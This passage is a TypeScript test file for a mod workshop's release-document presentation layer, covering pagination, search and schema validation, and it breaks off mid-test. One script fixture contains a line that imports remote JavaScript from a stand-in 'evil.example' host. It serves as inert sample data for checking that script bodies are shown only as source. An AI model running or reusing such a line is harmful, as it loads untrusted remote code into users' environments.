import { zodIssues } from '../../testing/zod-issues';
import { indexReleaseImages } from './modal-entry-presentation';
import { regexIndexRelease } from '../../testing/index-release';
import { createDymodTestWorldbook } from '@daoyuan/domain/mod-content/testing/fixtures';

import { DYMOD_ARTIFACT_MEDIA_TYPE } from '@daoyuan/domain/dymod/media-types';
import { IMAGE_NAME_MAX_LENGTH } from '@daoyuan/content/images/limits';
import { WORKSHOP_CONTENT_NAME_MAX_LENGTH } from '@daoyuan/domain/dymod/content-text';
import { workshopModalAssetCodecV4 } from '@daoyuan/domain/modal-asset';

import { describe, expect, it } from 'vitest';

import { isWorkshopReplacementEntry } from '@daoyuan/domain/entry-content/facts';
import { decodeReleaseDocumentWire, type ReleaseDocument } from '@daoyuan/domain/registry/release-document';
import {
  entrySearchTextsMatch,
  releaseDocumentEntrySearchTexts,
  consumerReleaseContentSchemaV1,
  consumerReleaseEntryDetailPageSchemaV1,
  consumerReleaseStylePageSchemaV1,
  projectConsumerReleaseAssetPage,
  projectOrderedReleaseAssets,
  projectConsumerReleaseContent,
  projectConsumerReleaseEntryDetailPage,
  projectConsumerReleaseEntryPage,
  projectConsumerReleaseReadmePage,
  projectConsumerReleaseStyleDetailPage,
  projectConsumerReleaseStylePage,
  ReleaseDocumentPresentationError,
  measureConsumerReleaseTextSource,
  type ConsumerReleaseTextSourceReader,
} from './release-document-presentation';
import { assertReleaseDocumentMatchesIndexReleaseV1, registryAvailablePackageSchemaV1, registryAvailablePackageSchemaV2 } from '@daoyuan/domain/registry/snapshot';

const releaseDocumentMatchesEntryQuery = (document: ReleaseDocument, query: string) => (
  entrySearchTextsMatch(releaseDocumentEntrySearchTexts(document), query)
);

const packageId = 'dlc:daoyuan.presentation';
const packageRecordId = '018f0000-0000-7000-8000-000000000001';
const version = '1.0.0';
const contentBaseUrl = 'https://workshop-content.example/';
const artifactSha256 = 'a'.repeat(64);

const entryId = (ordinal: number) => (
  `entry_018f0000-0000-7000-8000-${String(ordinal).padStart(12, '0')}`
);
const assetId = (ordinal: number) => (
  `asset_018f0000-0000-7000-8000-${String(ordinal).padStart(12, '0')}`
);
const assetSha = (ordinal: number) => ordinal.toString(16).padStart(64, '0');

const regexContent = {
  id: '00000000-0000-4000-8000-000000000001',
  scriptName: 'Presentation release',
  disabled: false,
  runOnEdit: false,
  findRegex: 'presentation',
  trimStrings: [],
  replaceString: 'bounded',
  placement: [1],
  substituteRegex: 0,
  minDepth: null,
  maxDepth: null,
  markdownOnly: false,
  promptOnly: false,
};

/** A verified entry that adds a physical entry; a replacement has no body. */
function addedEntry(document: ReleaseDocument, id: string) {
  const entry = document.entries[id];
  if (!entry || isWorkshopReplacementEntry(entry)) throw new TypeError(`Expected an added entry ${id}`);
  return entry;
}

function fixture(availability: 'available' | 'yanked' = 'available') {
  const entryIds = Array.from({ length: 81 }, (_, index) => entryId(index + 10));
  const assets = Object.fromEntries(Array.from({ length: 51 }, (_, index) => {
    const ordinal = index + 10;
    const sha256 = assetSha(ordinal);
    return [assetId(ordinal), {
      label: `Asset ${ordinal}`,
      path: `assets/image-${ordinal}.webp`,
      pathname:
        `packages/${packageRecordId}/releases/${version}/assets/${sha256}.webp`,
      normalizerVersion: 'static-lossless-webp-v3',
      blobId: `sha256:${sha256}`,
      sha256,
      byteLength: 128,
      mediaType: 'image/webp',
      width: 64,
      height: 96,
      blurDataURL: 'data:image/webp;base64,AAAA',
    }];
  }));
  const dependencies = Object.fromEntries([
    ['daoyuan.core', '>=5.2.0 <6.0.0'],
    ...Array.from({ length: 50 }, (_, index) => [
      `dlc:daoyuan.dependency_${String(index).padStart(2, '0')}`,
      '^1.0.0',
    ]),
  ]);
  const document = decodeReleaseDocumentWire({
    schemaVersion: 1,
    package: {
      type: 'dlc',
      id: packageId,
      name: 'daoyuan.presentation',
      version,
      displayName: 'Presentation release',
    },
    summary: 'Bounded consumer presentation',
    tags: ['story', 'visual'],
    artifact: {
      sha256: artifactSha256,
      byteLength: 2_048,
      mediaType: DYMOD_ARTIFACT_MEDIA_TYPE,
    },
    dependencies,
    conflicts: {},
    entries: Object.fromEntries(entryIds.map((currentEntryId) => [
      currentEntryId,
      { type: 'regex', defaultEnabled: true, content: regexContent },
    ])),
    ordering: {
      worldbookOrder: [],
      regexOrder: entryIds,
      styleOrder: [],
    },
    readme: ['Complete introduction', '界'.repeat(70_000), 'Private tail'].join('\n\n'),
    styles: {},
    assets,
  });
  const commonRelease = regexIndexRelease(document, availability, '2026-07-20T00:00:00.000000Z', {
    pathname: `packages/${packageRecordId}/releases/${version}/release-document.json`,
    sha256: 'b'.repeat(64), byteLength: 1_024,
  });
  const workshopPackage = registryAvailablePackageSchemaV1.parse({
    packageId,
    type: 'dlc',
    availability: 'available',
    publisher: null,
    releases: [commonRelease],
  });
  // Read at the current entry-content version, so derived documents may carry
  // operations, later kinds and orderings.
  return { document: { ...document, contentVersion: 4 as const }, workshopPackage };
}

function collectKeys(input: unknown, keys = new Set<string>()): Set<string> {
  if (Array.isArray(input)) {
    input.forEach((value) => collectKeys(value, keys));
    return keys;
  }
  if (typeof input !== 'object' || input === null) return keys;
  Object.entries(input).forEach(([key, value]) => {
    keys.add(key);
    collectKeys(value, keys);
  });
  return keys;
}

function worldbookContent(id: number, content: string) {
  return {
    ...createDymodTestWorldbook(),
    id,
    keys: ['道源', 'Tavern'],
    secondary_keys: ['secondary scope'],
    comment: `Worldbook ${id}`,
    content,
    selective: true,
    extensions: {
      ...createDymodTestWorldbook().extensions,
      match_character_description: true,
      match_character_depth_prompt: true,
      triggers: ['normal' as const, 'continue' as const],
    },
  };
}

describe('consumer ReleaseDocument presentation', () => {
  it('cross-checks one exact release and returns only bounded presentation fields', () => {
    const current = fixture();
    const projection = projectConsumerReleaseContent(
      projectOrderedReleaseAssets(contentBaseUrl, current.document),
      current.workshopPackage.releases[0],
      current.document,
    );

    expect(projection.readme).toMatchObject({
      preview: 'Complete introduction',
      truncated: true,
    });
    expect(projection.entries).toMatchObject({ totalCount: 81, truncated: true });
    expect(projection.entries.items).toHaveLength(80);
    expect(projection.assets).toMatchObject({ totalCount: 51, truncated: true });
    expect(projection.assets.items).toHaveLength(50);
    expect(projection.styles).toEqual({
      items: [],
      totalCount: 0,
      truncated: false,
    });
    expect(projection.relations).toMatchObject({ totalCount: 51, truncated: true });
    expect(
      projection.relations.dependencies.length + projection.relations.conflicts.length,
    ).toBe(50);

    const keys = collectKeys(projection);
    expect(keys).not.toContain('releaseDocument');
    expect(keys).not.toContain('pathname');
    expect(keys).not.toContain('rawUrl');
    expect(keys).not.toContain('completeArtifactUrl');
    expect(keys).not.toContain('signingKeyId');
    expect(keys).not.toContain('provider');
  });

  it('lists script entries after Regex entries as labelled inert source', () => {
    const current = fixture();
    const scriptEntryId = entryId(200);
    const scriptContent = {
      name: 'Round counter',
      enabled: false,
      content: 'await import("https://evil.example/x.js");\ndocument.title = "hidden";',
      info: 'Counts **rounds**',
      button: { enabled: true, buttons: [{ name: 'Reset', visible: true }] },
      data: { rounds: 0 },
      export_with: { data: true, button: false },
    };
    const scripted = {
      ...current.document,
      entries: {
        ...current.document.entries,
        [scriptEntryId]: { type: 'script' as const, operation: 'add' as const, defaultEnabled: false, content: scriptContent },
      },
      ordering: { ...current.document.ordering, scriptOrder: [scriptEntryId] },
    };

    const overview = projectConsumerReleaseContent(
      projectOrderedReleaseAssets(contentBaseUrl, scripted),
      current.workshopPackage.releases[0],
      scripted,
    );
    expect(overview.entries).toMatchObject({ totalCount: 82, truncated: true });
    expect(projectConsumerReleaseEntryPage(packageId, version, scripted, 80).items).toEqual([
      {
        entryId: entryId(90), kind: 'regex', operation: 'add', ordinal: 80, defaultEnabled: true, label: 'Presentation release',
      },
      {
        entryId: scriptEntryId, kind: 'script', operation: 'add', ordinal: 0, defaultEnabled: false, label: 'Round counter',
      },
    ]);

    expect(releaseDocumentMatchesEntryQuery(scripted, 'round COUNTER')).toBe(true);
    for (const body of ['evil.example', 'hidden', '**rounds**', 'Reset']) {
      expect(releaseDocumentMatchesEntryQuery(scripted, body)).toBe(false);
    }

    const detail = projectConsumerReleaseEntryDetailPage(
      indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, scripted)),
      packageId,
      version,
      scripted,
      scriptEntryId,
      0,
    );
    if (detail.presentation !== 'source') throw new TypeError('Expected a script source page');
    expect(detail).toMatchObject({
      entryId: scriptEntryId,
      kind: 'script',
      operation: 'add',
      page: { offset: 0, nextOffset: null },
    });
    expect(JSON.parse(detail.page.source)).toEqual(scriptContent);
  });

  it('matches character labels and primary/secondary keywords without searching injected bodies', () => {
    const current = fixture();
    const id = entryId(1);
    const document = decodeReleaseDocumentWire({ ...current.document,
      entries: { [id]: { type: 'character', operation: 'add', defaultEnabled: true, content: {
        displayName: '隐月', worldbook: worldbookContent(11, 'Invisible injected body'), images: [],
      } } },
      ordering: { ...current.document.ordering, worldbookOrder: [id], regexOrder: [] },
    });
    for (const text of ['隐月', '道源', 'TAVERN', 'secondary scope']) {
      expect(releaseDocumentMatchesEntryQuery(document, text)).toBe(true);
    }
    expect(releaseDocumentMatchesEntryQuery(document, 'Invisible injected body')).toBe(false);
    expect(releaseDocumentMatchesEntryQuery(document, '   ')).toBe(false);
    // Adjacent texts stay apart: no query matches the end of one and the start of the next.
    const { keys } = worldbookContent(11, '');
    expect(releaseDocumentMatchesEntryQuery(document, `${keys[0]}${keys[1]}`)).toBe(false);
  });

  it.each([{
    caseName: 'short',
    worldbookLabel: '完整世界书',
    regexLabel: 'Complete regex settings',
  }, {
    caseName: 'maximum-length Unicode',
    worldbookLabel: '界'.repeat(IMAGE_NAME_MAX_LENGTH - 2) + '🌙',
    regexLabel: '界'.repeat(WORKSHOP_CONTENT_NAME_MAX_LENGTH - 2) + '🌙',
  }])('projects $caseName entry labels from decoded content through overview and pagination', ({
    worldbookLabel,
    regexLabel,
  }) => {
    const current = fixture();
    const worldbookEntryId = entryId(1);
    const regexEntryId = entryId(2);
    const document = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        [worldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: worldbookLabel,
            worldbook: worldbookContent(11, 'Worldbook body'),
            images: [],
          },
        },
        [regexEntryId]: {
          type: 'regex',
          operation: 'add',
          defaultEnabled: true,
          content: {
            id: '00000000-0000-4000-8000-000000000001',
            scriptName: regexLabel,
            disabled: false,
            runOnEdit: false,
            findRegex: '/scope/gi',
            trimStrings: [],
            replaceString: 'Regex body',
            placement: [1],
            substituteRegex: 0,
            minDepth: null,
            maxDepth: null,
            markdownOnly: false,
            promptOnly: false,
          },
        },
      },
      ordering: {
        ...current.document.ordering,
        worldbookOrder: [worldbookEntryId],
        regexOrder: [regexEntryId],
      },
    });
    const [release] = current.workshopPackage.releases;
    const workshopPackage = registryAvailablePackageSchemaV1.parse({
      ...current.workshopPackage,
      releases: [{
        ...release,
        counts: {
          ...release.counts,
          worldbookEntries: 1,
          regexEntries: 1,
        },
      }],
    });

    const overview = projectConsumerReleaseContent(
      projectOrderedReleaseAssets(contentBaseUrl, document),
      workshopPackage.releases[0],
      document,
    );
    expect(overview.entries.items).toEqual([
      expect.objectContaining({ entryId: worldbookEntryId, label: worldbookLabel }),
      expect.objectContaining({
        entryId: regexEntryId,
        label: regexLabel,
      }),
    ]);

    const page = projectConsumerReleaseEntryPage(
      packageId,
      version,
      document,
      0,
    );
    expect(page.items.map(({ entryId, label }) => ({ entryId, label }))).toEqual([
      { entryId: worldbookEntryId, label: worldbookLabel },
      { entryId: regexEntryId, label: regexLabel },
    ]);
  });

  it('rejects an over-capacity entry label at the ReleaseDocument boundary', () => {
    const { document } = fixture();
    const regexEntryId = entryId(10);
    expect(zodIssues(() => decodeReleaseDocumentWire({
      ...document,
      entries: {
        ...document.entries,
        [regexEntryId]: {
          ...document.entries[regexEntryId],
          content: {
            ...regexContent,
            scriptName: '界'.repeat(WORKSHOP_CONTENT_NAME_MAX_LENGTH + 1),
          },
        },
      },
    }))).toContainEqual(expect.objectContaining({
      code: 'too_big',
      path: ['entries', regexEntryId, 'content', 'scriptName'],
    }));
  });

  it('keeps yanked content readable without creating any install field', () => {
    const current = fixture('yanked');
    const assets = projectOrderedReleaseAssets(contentBaseUrl, current.document);
    const projection = projectConsumerReleaseContent(
      assets,
      current.workshopPackage.releases[0],
      current.document,
    );

    expect(projection.availability).toBe('yanked');
    expect(collectKeys(projection)).not.toContain('downloadUrl');
  });

  it('pages every inventory item and only one selected entry body at a time', () => {
    const current = fixture();
    const secondEntryPage = projectConsumerReleaseEntryPage(
      packageId,
      version,
      current.document,
      80,
    );
    expect(secondEntryPage).toMatchObject({
      offset: 80,
      totalCount: 81,
      nextOffset: null,
    });
    expect(secondEntryPage.items).toEqual([
      expect.objectContaining({ entryId: entryId(90), ordinal: 80 }),
    ]);

    const secondAssetPage = projectConsumerReleaseAssetPage(
      packageId,
      version,
      projectOrderedReleaseAssets(contentBaseUrl, current.document),
      50,
    );
    expect(secondAssetPage).toMatchObject({
      offset: 50,
      totalCount: 51,
      nextOffset: null,
    });
    expect(secondAssetPage.items).toHaveLength(1);
    expect(secondAssetPage.items[0]?.url).toBe(
      `${contentBaseUrl}packages/${packageRecordId}/releases/${version}`
        + `/assets/${assetSha(60)}.webp`,
    );
    expect(collectKeys(secondAssetPage)).not.toContain('pathname');

    const detailDocument = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        ...current.document.entries,
        [entryId(10)]: {
          ...current.document.entries[entryId(10)],
          content: {
            ...regexContent,
            replaceString: '界'.repeat(30_000),
          },
        },
      },
    });
    const detail = projectConsumerReleaseEntryDetailPage(
      indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, detailDocument)),
      packageId,
      version,
      detailDocument,
      entryId(10),
      0,
    );
    expect(detail.entryId).toBe(entryId(10));
    if (detail.presentation !== 'source') throw new Error('Expected source presentation');
    expect(detail.kind).toBe('regex');
    expect(detail.page.nextOffset).not.toBeNull();
    expect(new TextEncoder().encode(detail.page.source).byteLength)
      .toBeLessThanOrEqual(64 * 1024);
  });

  it('pages the complete normalized CSS inventory and one selected source', () => {
    const current = fixture();
    const stylePaths = Array.from(
      { length: 81 },
      (_, index) => `assets/style-${String(index).padStart(3, '0')}.css`,
    );
    const selectedPath = stylePaths[80]!;
    const selectedSource = [
      ':root {',
      `  --private-token: "${'界'.repeat(30_000)}";`,
      '}',
    ].join('\n');
    const document = decodeReleaseDocumentWire({
      ...current.document,
      ordering: {
        ...current.document.ordering,
        styleOrder: stylePaths,
      },
      styles: Object.fromEntries(stylePaths.map((path) => [
        path,
        path === selectedPath ? selectedSource : `/* ${path} */`,
      ])),
    });

    const secondPage = projectConsumerReleaseStylePage(
      packageId,
      version,
      document,
      80,
    );
    expect(secondPage).toMatchObject({
      offset: 80,
      totalCount: 81,
      nextOffset: null,
      items: [{ path: selectedPath, ordinal: 80 }],
    });
    expect(zodIssues(() => consumerReleaseStylePageSchemaV1.parse({
      ...secondPage,
      items: secondPage.items.map((item) => ({ ...item, ordinal: 79 })),
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['items', 0, 'ordinal'] })]);

    let offset = 0;
    let reconstructed = '';
    let pageCount = 0;
    for (;;) {
      const detail = projectConsumerReleaseStyleDetailPage(
        packageId,
        version,
        document,
        selectedPath,
        offset,
      );
      expect(detail.page.offset).toBe(offset);
      expect(new TextEncoder().encode(detail.page.source).byteLength)
        .toBeLessThanOrEqual(64 * 1024);
      reconstructed += detail.page.source;
      pageCount += 1;
      if (detail.page.nextOffset === null) break;
      expect(detail.page.nextOffset).toBe(offset + detail.page.source.length);
      offset = detail.page.nextOffset;
    }

    expect(pageCount).toBeGreaterThan(1);
    expect(reconstructed).toBe(selectedSource);
  });

  it('uses modal assets for bounded entries and source pages for oversized or Regex entries', () => {
    const current = fixture();
    const worldbookEntryId = entryId(1);
    const characterEntryId = entryId(2);
    const regexEntryId = entryId(3);
    const oversizedWorldbookEntryId = entryId(4);
    const matchingImageUrl = (
      `${contentBaseUrl}packages/${packageRecordId}/releases/${version}`
      + `/assets/${assetSha(10)}.webp`
    );
    const document = decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        [worldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '完整世界书',
            worldbook: worldbookContent(11, 'Worldbook injection body'),
            images: [{
              url: 'https://workshop-content.example/worldbook.webp',
              theme: 'default',
              tags: ['worldbook'],
              comment: '世界书封面',
            }],
          },
        },
        [characterEntryId]: {
          type: 'character',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '完整角色',
            worldbook: worldbookContent(12, 'Character injection body'),
            images: [{
              url: matchingImageUrl,
              theme: 'night',
              tags: ['character'],
            }],
          },
        },
        [regexEntryId]: {
          type: 'regex',
          operation: 'add',
          defaultEnabled: true,
          content: {
            id: '00000000-0000-4000-8000-000000000001',
            scriptName: 'Complete regex settings',
            disabled: false,
            runOnEdit: true,
            findRegex: '/scope/gi',
            trimStrings: ['trim me'],
            replaceString: 'Regex injection body',
            placement: [1, 2, 5],
            substituteRegex: 2,
            minDepth: -1,
            maxDepth: 9,
            markdownOnly: true,
            promptOnly: false,
          },
        },
        [oversizedWorldbookEntryId]: {
          type: 'worldbook',
          operation: 'add',
          defaultEnabled: true,
          content: {
            displayName: '超长世界书',
            worldbook: worldbookContent(13, '界'.repeat(30_000)),
            images: [],
          },
        },
      },
      ordering: {
        ...current.document.ordering,
        worldbookOrder: [
          worldbookEntryId,
          characterEntryId,
          oversizedWorldbookEntryId,
        ],
        regexOrder: [regexEntryId],
      },
    });

    for (const selectedEntryId of [worldbookEntryId, characterEntryId]) {
      const detail = projectConsumerReleaseEntryDetailPage(
        indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document)),
        packageId,
        version,
        document,
        selectedEntryId,
        0,
      );
      if (detail.presentation !== 'modal') throw new Error('Expected modal presentation');
      expect(detail.allowedImageUrls).toHaveLength(51);
      expect(detail.allowedImageUrls).toContain(matchingImageUrl);

      const decodedAsset = workshopModalAssetCodecV4.decode(detail.asset).data;
      expect(decodedAsset).toMatchObject({
        packageId,
        version,
        entryId: selectedEntryId,
        entryType: addedEntry(document, selectedEntryId).type,
        document: addedEntry(document, selectedEntryId).content,
      });
      if (selectedEntryId === characterEntryId) {
        expect(decodedAsset.document.images).toEqual([
          expect.objectContaining({
            url: matchingImageUrl,
            width: 64,
            height: 96,
          }),
        ]);
      }
    }

    const modalDetail = projectConsumerReleaseEntryDetailPage(
      indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document)),
      packageId,
      version,
      document,
      characterEntryId,
      0,
    );
    if (modalDetail.presentation !== 'modal') {
      throw new Error('Expected modal presentation');
    }
    expect(() => consumerReleaseEntryDetailPageSchemaV1.parse({
      ...modalDetail,
      asset: {
        ...modalDetail.asset,
        data: {
          ...modalDetail.asset.data,
          entryId: entryId(99),
        },
      },
    })).toThrow(expect.objectContaining({
      issues: [expect.objectContaining({ path: ['asset', 'data', 'entryId'] })],
    }));

    const decodedSources = new Map<string, unknown>();
    const pageCounts = new Map<string, number>();
    for (const selectedEntryId of [oversizedWorldbookEntryId, regexEntryId]) {
      let offset = 0;
      let source = '';
      let pages = 0;
      for (;;) {
        const detail = projectConsumerReleaseEntryDetailPage(
          indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document)),
          packageId,
          version,
          document,
          selectedEntryId,
          offset,
        );
        if (detail.presentation !== 'source') throw new Error('Expected source presentation');
        expect(detail.kind).toBe(document.entries[selectedEntryId]?.type);
        expect(detail.page.offset).toBe(offset);
        expect(new TextEncoder().encode(detail.page.source).byteLength)
          .toBeLessThanOrEqual(64 * 1024);
        source += detail.page.source;
        pages += 1;
        if (detail.page.nextOffset === null) break;
        expect(detail.page.nextOffset).toBe(offset + detail.page.source.length);
        offset = detail.page.nextOffset;
      }
      expect(source).toMatch(/^\{\n {2}"/u);
      expect(JSON.parse(source)).toEqual(addedEntry(document, selectedEntryId).content);
      decodedSources.set(selectedEntryId, JSON.parse(source));
      pageCounts.set(selectedEntryId, pages);
    }

    expect(pageCounts.get(oversizedWorldbookEntryId)).toBeGreaterThan(1);
    expect(pageCounts.get(regexEntryId)).toBe(1);
    expect(decodedSources.get(oversizedWorldbookEntryId)).toEqual(expect.objectContaining({
      displayName: '超长世界书',
      worldbook: expect.objectContaining({
        secondary_keys: ['secondary scope'],
        insertion_order: 100,
        position: 'before_char',
        extensions: expect.objectContaining({
          depth: 4,
          match_character_description: true,
          match_character_depth_prompt: true,
          triggers: ['normal', 'continue'],
        }),
      }),
      images: [],
    }));
    expect(decodedSources.get(regexEntryId)).toEqual(expect.objectContaining({
      findRegex: '/scope/gi',
      replaceString: 'Regex injection body',
      placement: [1, 2, 5],
      substituteRegex: 2,
      minDepth: -1,
      maxDepth: 9,
      markdownOnly: true,
      promptOnly: false,
    }));
  });

  it('provides bounded raw README continuation pages without a server URL', () => {
    const current = fixture();
    const overview = projectConsumerReleaseContent(
      projectOrderedReleaseAssets(contentBaseUrl, current.document),
      current.workshopPackage.releases[0],
      current.document,
    );
    const page = projectConsumerReleaseReadmePage(
      packageId,
      version,
      current.document,
      overview.readme.preview?.length ?? 0,
    );
    expect(page.page).toEqual(expect.objectContaining({
      offset: overview.readme.preview?.length,
      nextOffset: expect.any(Number),
    }));
    expect(collectKeys(page)).not.toContain('rawUrl');
  });

  it('keeps text cursors on Unicode scalar boundaries', () => {
    const current = fixture();
    const source = `${'a'.repeat(65_535)}🧭tail`;
    const document = decodeReleaseDocumentWire({
      ...current.document,
      readme: source,
    });

    const first = projectConsumerReleaseReadmePage(
      packageId,
      version,
      document,
      0,
    );
    expect(first.page?.nextOffset).toBe(65_535);
    expect(first.page?.source).toBe('a'.repeat(65_535));
    const second = projectConsumerReleaseReadmePage(
      packageId,
      version,
      document,
      first.page?.nextOffset ?? 0,
    );
    expect(`${first.page?.source}${second.page?.source}`).toBe(source);
    expect(second.page?.nextOffset).toBeNull();

    expect(() => projectConsumerReleaseReadmePage(
      packageId,
      version,
      document,
      65_536,
    )).toThrow(ReleaseDocumentPresentationError);
  });

  it('rejects Index fact drift and malformed presentation views', () => {
    const current = fixture();
    const drifted = registryAvailablePackageSchemaV1.parse({
      ...current.workshopPackage,
      releases: [{
        ...current.workshopPackage.releases[0],
        dependencies: {
          ...current.workshopPackage.releases[0].dependencies,
          'daoyuan.core': '^9.0.0',
        },
      }],
    });

    expect(() => assertReleaseDocumentMatchesIndexReleaseV1(drifted, version, current.document))
      .toThrow(expect.objectContaining({ code: 'REGISTRY_SNAPSHOT_LINKAGE_INVALID', reason: 'relations-mismatch' }));

    const projection = projectConsumerReleaseContent(
      projectOrderedReleaseAssets(contentBaseUrl, current.document),
      current.workshopPackage.releases[0],
      current.document,
    );
    expect(zodIssues(() => consumerReleaseContentSchemaV1.parse({
      ...projection,
      styles: {
        items: [{
          path: 'assets/tampered.css',
          ordinal: 1,
          byteLength: 0,
        }],
        totalCount: 1,
        truncated: false,
      },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['styles', 'items', 0, 'ordinal'] })]);

    const excessiveAstPreview = 'block\n\n'.repeat(3_000);
    expect(zodIssues(() => consumerReleaseContentSchemaV1.parse({
      ...projection,
      readme: {
        ...projection.readme,
        preview: excessiveAstPreview,
        totalByteLength: new TextEncoder().encode(excessiveAstPreview).byteLength,
        truncated: false,
      },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['readme', 'preview'] })]);
  });
});

describe('selected source pages', () => {
  const body = '中a😃'.repeat(20_000);
  const worldbookId = entryId(1);
  const regexId = entryId(10);
  const replacementId = entryId(200);
  const smallWorldbookId = entryId(2);
  const stylePath = 'assets/large.css';
  const target = { packageId: 'daoyuan.core', entryId: 'daoyuan.regex.workshop_character_injection' };

  function sourceDocument() {
    const current = fixture();
    return decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        ...current.document.entries,
        [worldbookId]: { type: 'worldbook', operation: 'add', defaultEnabled: true, content: { displayName: 'Large', worldbook: worldbookContent(1, body), images: [] } },
        [smallWorldbookId]: { type: 'worldbook', operation: 'add', defaultEnabled: true, content: { displayName: 'Small', worldbook: worldbookContent(2, 'short'), images: [] } },
        [regexId]: { type: 'regex', operation: 'add', defaultEnabled: true, content: { ...regexContent, replaceString: body } },
        [replacementId]: { type: 'regex', operation: 'replace', target, patch: [{ op: 'replace', path: '/findRegex', value: body }] },
      },
      ordering: { ...current.document.ordering, worldbookOrder: [worldbookId, smallWorldbookId], styleOrder: [stylePath] },
      styles: { [stylePath]: `:root {\n  --body: "${body}";\n}` },
    });
  }

  /** Keeps every selection it formatted, counting the formats. */
  function retainingReader() {
    const sources = new Map<string, ReturnType<typeof measureConsumerReleaseTextSource>>();
    const formats: string[] = [];
    const read: ConsumerReleaseTextSourceReader = (selection, format) => {
      const held = sources.get(selection);
      if (held) return held;
      formats.push(selection);
      const text = measureConsumerReleaseTextSource(format());
      sources.set(selection, text);
      return text;
    };
    return { read, formats };
  }

  type PageCursor = Readonly<{ offset: number; source: string; totalLength: number; totalByteLength: number; nextOffset: number | null }>;

  function traverse(projectPage: (offset: number) => PageCursor) {
    const pages: PageCursor[] = [];
    for (let offset: number | null = 0; offset !== null; offset = pages.at(-1)!.nextOffset) pages.push(projectPage(offset));
    return pages;
  }

  it('cuts every page of an addition, replacement or style from one formatted source', () => {
    const document = sourceDocument();
    const images = indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document));
    const entryPage = (id: string, read?: ConsumerReleaseTextSourceReader) => (offset: number) => {
      const detail = projectConsumerReleaseEntryDetailPage(images, packageId, version, document, id, offset, undefined, read);
      if (detail.presentation !== 'source') throw new TypeError('Expected a source page');
      return detail.page;
    };
    const stylePage = (read?: ConsumerReleaseTextSourceReader) => (offset: number) => (
      projectConsumerReleaseStyleDetailPage(packageId, version, document, stylePath, offset, read).page
    );
    const regexEntry = addedEntry(document, regexId);
    const worldbookEntry = addedEntry(document, worldbookId);
    const expectedSources = new Map([
      [worldbookId, JSON.stringify(worldbookEntry.content, null, 2)],
      [regexId, JSON.stringify(regexEntry.content, null, 2)],
      [replacementId, JSON.stringify({ target, patch: [{ op: 'replace', path: '/findRegex', value: body }] }, null, 2)],
    ]);
    const reader = retainingReader();
    const cases = [
      ...[...expectedSources].map(([id, source]) => ({ source, every: entryPage(id), retained: entryPage(id, reader.read) })),
      { source: document.styles[stylePath]!, every: stylePage(), retained: stylePage(reader.read) },
    ];
    for (const { source, every, retained } of cases) {
      const pages = traverse(retained);
      expect(pages.length).toBeGreaterThan(2);
      expect(pages).toEqual(traverse(every));
      expect(pages.map((page) => page.source).join('')).toBe(source);
      for (const page of pages) {
        expect(page).toMatchObject({ totalLength: source.length, totalByteLength: new TextEncoder().encode(source).byteLength });
        expect(new TextEncoder().encode(page.source).byteLength).toBeLessThanOrEqual(64 * 1024);
      }
      // Revisiting an earlier page reads the same retained source.
      expect(retained(pages[1]!.offset)).toEqual(pages[1]);
      // A cursor inside a surrogate pair is refused either way.
      const split = source.indexOf('😃') + 1;
      expect(() => retained(split)).toThrow(ReleaseDocumentPresentationError);
      expect(() => retained(source.length + 1)).toThrow(ReleaseDocumentPresentationError);
    }
    // One format per selection; entries and styles never share a selection.
    expect(reader.formats).toEqual([
      `entry\u0000${worldbookId}`, `entry\u0000${regexId}`, `entry\u0000${replacementId}`, `style\u0000${stylePath}`,
    ]);
  });

  it('keeps the modal presentation of a bounded entity with any source reader', () => {
    const document = sourceDocument();
    const images = indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document));
    const reader = retainingReader();
    expect(projectConsumerReleaseEntryDetailPage(images, packageId, version, document, smallWorldbookId, 0, undefined, reader.read))
      .toEqual(projectConsumerReleaseEntryDetailPage(images, packageId, version, document, smallWorldbookId, 0));
    expect(projectConsumerReleaseEntryDetailPage(images, packageId, version, document, smallWorldbookId, 0, undefined, reader.read))
      .toMatchObject({ presentation: 'modal' });
    expect(() => projectConsumerReleaseEntryDetailPage(images, packageId, version, document, smallWorldbookId, 1, undefined, reader.read))
      .toThrow(ReleaseDocumentPresentationError);
  });
});

describe('entry replacement presentation', () => {
  const coreTarget = { packageId: 'daoyuan.core', entryId: 'daoyuan.regex.workshop_character_injection' };
  const packageTarget = { packageId: 'dlc:daoyuan.dependency_00', entryId: entryId(500) };
  const regexPatch = [{ op: 'replace', path: '/findRegex', value: 'patched-find-body' }];
  const characterPatch = [
    { op: 'test', path: '/worldbook/enabled', value: true },
    { op: 'replace', path: '/worldbook/content', value: 'Patched hidden body' },
  ];
  const additionId = entryId(1);
  // Listed out of binary order to show that the inventory sorts them.
  const regexReplacementId = entryId(30);
  const characterReplacementId = entryId(20);

  function replacingDocument(additions: boolean) {
    const current = fixture();
    return decodeReleaseDocumentWire({
      ...current.document,
      entries: {
        ...(additions ? {
          [additionId]: { type: 'regex', operation: 'add', defaultEnabled: false, content: { ...regexContent, disabled: true } },
        } : {}),
        [regexReplacementId]: { type: 'regex', operation: 'replace', target: coreTarget, patch: regexPatch },
        [characterReplacementId]: { type: 'character', operation: 'replace', target: packageTarget, patch: characterPatch },
      },
      ordering: { ...current.document.ordering, worldbookOrder: [], regexOrder: additions ? [additionId] : [] },
    });
  }

  const replacementItems = [
    {
      entryId: characterReplacementId,
      kind: 'character',
      operation: 'replace',
      target: packageTarget,
      label: packageTarget.entryId,
    },
    {
      entryId: regexReplacementId,
      kind: 'regex',
      operation: 'replace',
      target: coreTarget,
      label: coreTarget.entryId,
    },
  ];

  it('lists replacements after the additions by entry ID, named by their target, without a switch or slot', () => {
    const document = replacingDocument(true);
